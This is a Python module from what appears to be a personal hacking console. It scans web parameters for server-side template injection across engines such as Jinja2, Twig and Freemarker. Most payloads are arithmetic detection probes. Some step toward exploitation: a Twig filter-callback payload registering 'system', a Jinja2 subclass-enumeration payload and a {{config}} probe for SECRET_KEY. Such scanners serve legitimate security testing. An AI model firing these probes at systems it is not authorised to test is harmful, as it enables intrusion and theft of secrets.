# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_ssti.py — NEW FILE. Template injection (SSTI).
import urllib.parse
import re
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_ssti",
    "category": "web",
    "description": "Server-side template injection — Jinja/Twig/Freemarker/ERB/etc",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "PARAM": "",
    "DELAY": "0.3",
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]

# SSTI detection payloads: each engine has a math expression that if evaluated
# proves the template engine is executing
PAYLOADS = {
    "jinja2": [
        ("{{7*7}}", "49"),
        ("{{7*'7'}}", "7777777"),
        ("{{config}}", "SECRET_KEY"),
    ],
    "twig": [
        ("{{7*7}}", "49"),
        ("{{7*'7'}}", "49"),  # twig does not multiply strings
        ("{{_self.env.registerUndefinedFilterCallback('system')}}", ""),
    ],
    "freemarker": [
        ("${7*7}", "49"),
        ("<#assign x='a'><#assign y='b'>${x}${y}", "ab"),
    ],
    "erb": [
        ("<%= 7*7 %>", "49"),
    ],
    "velocity": [
        ("#set($x=7*7) $x", "49"),
    ],
    "mako": [
        ("${7*7}", "49"),
    ],
    "spel": [
        ("${7*7}", "49"),
    ],
    "ognl": [
        ("%{7*7}", "49"),
    ],
    "jinja2_flask": [
        ("{{7*7}}", "49"),
        ("{{ ''.__class__.__mro__[1].__subclasses__() }}", "subprocess"),
    ],
    "pug": [
        ("#{7*7}", "49"),
    ],
}


def _test_param(client, url, param, payload, expected, findings):
    parsed = urllib.parse.urlparse(url)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    if not qs and param:
        qs[param] = payload
        url_use = url
    else:
        qs[param] = payload
        url_use = urllib.parse.urlunparse(parsed._replace(query=""))
    test_url = url_use + ("&" if "?" in url_use else "?") + urllib.parse.urlencode(qs)
    try:
        r = client.get(test_url, timeout=10)
        if r.ok and expected in (r.body or ""):
            return True
    except Exception:
        pass
    return False


def run(options, findings=None):
    given = options["TARGET"].strip()
    param_opt = options.get("PARAM", "").strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"
    delay = float(options.get("DELAY", "0.3"))

    client = get_client(findings.workspace if findings else "default")
    module("SSTI (TEMPLATE INJECTION)")
    info(f"Target: {given}")

    # decide targets
    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
        info(f"expanded to {len(targets)} param-bearing URL(s)")
    else:
        targets = [given]

    # get params from first target
    parsed = urllib.parse.urlparse(targets[0])
    params = list(urllib.parse.parse_qs(parsed.query).keys())
    if param_opt:
        params = [param_opt]
    if not params:
        info("no params on target — trying common param names")
        params = ["name", "q", "search", "page", "template", "view", "file", "user", "message", "input"]

    divider()
    info(f"testing {len(params)} param(s) x {len(PAYLOADS)} engine(s)")

    # find baseline 49 could naturally appear in the page
    # so we test a random prime product first — reduce false positives
    safe_baseline_product = 47 * 53  # 2491
    baseline = client.get(targets[0])
    already_has_49 = "49" in (baseline.body or "") if baseline.ok else False
    if already_has_49:
        warn("'49' already in baseline response — will require a different probe")

    hits = 0
    for target in targets[:10]:
        for param in params:
            for engine, pay_list in PAYLOADS.items():
                for payload, expected in pay_list:
                    if not expected:
                        continue  # skip payloads without verification expected
                    # use fresh math for jinja2/freemarker etc — 7*7 = 49 but if 49 exists, use 7*17=119
                    actual_expected = expected
                    test_payload = payload
                    if expected == "49" and already_has_49:
                        # retest with different math
                        test_payload = payload.replace("7*7", "7*17")
                        actual_expected = "119"
                    if _test_param(client, target, param, test_payload, actual_expected, findings):
                        found(f"SSTI: {engine} via '{param}' with payload {test_payload!r}")
                        info(f"  response contains: {actual_expected}")
                        hits += 1
                        if findings:
                            findings.add_vuln({
                                "type": f"ssti_{engine}",
                                "url": target,
                                "param": param,
                                "detail": f"payload {test_payload!r} evaluated to {actual_expected}",
                            }, severity="HIGH")
                        break
                time.sleep(delay)

    divider()
    if hits:
        success(f"SSTI — {hits} confirmed injection(s)")
    else:
        info("SSTI — no confirmed injection detected")
        info("tip: try manual test: {{7*7}} in param")
